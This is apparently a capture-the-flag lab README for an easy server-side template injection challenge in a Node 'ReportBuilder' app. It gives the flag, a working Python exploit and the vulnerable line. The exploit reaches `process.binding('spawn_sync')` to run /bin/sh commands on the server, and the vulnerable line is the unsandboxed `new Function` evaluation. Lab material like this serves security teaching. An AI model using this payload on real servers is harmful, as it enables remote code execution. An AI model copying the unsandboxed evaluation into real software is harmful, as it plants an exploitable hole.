# Server-Side Template Injection (SSTI) — Easy

**Category:** 06-injection
**Flag:** `FLAG{ssti_easy_ok}`

## Objective

ReportBuilder evaluates `{{expr}}` blocks server-side with zero
sandboxing. This is genuine remote code execution, not just data
disclosure — `process` is a real Node global, reachable directly.

## Run

```bash
./run.sh   # port 14401
```

## Curl / Python

```python
import json, urllib.request

cwd = "<absolute path to this lab's easy/ directory>"
expr = ("process.binding('spawn_sync').spawn({"
        "file:'/bin/sh',args:['/bin/sh','-c','cat secret.txt'],"
        f"cwd:'{cwd}',"
        "stdio:[{type:'pipe',readable:true,writable:false},"
        "{type:'pipe',readable:false,writable:true},"
        "{type:'pipe',readable:false,writable:true}]"
        "}).output[1].toString()")
body = json.dumps({"template": "{{" + expr + "}}"}).encode()
req = urllib.request.Request("http://localhost:14401/api/render", data=body,
                              headers={"Content-Type": "application/json"}, method="POST")
print(urllib.request.urlopen(req).read().decode())
```

## The Bug

```js
const fn = new Function('return (' + expr + ')');   // 🚨 zero sandboxing
```

`new Function()` doesn't see `require` (that's module-local, not
global) — but `process` genuinely IS a global, visible as a bare
identifier. `process.binding('spawn_sync')` is Node's low-level,
synchronous process-spawning primitive — the same one `child_process`
is built on — reachable with no `require` call needed at all.
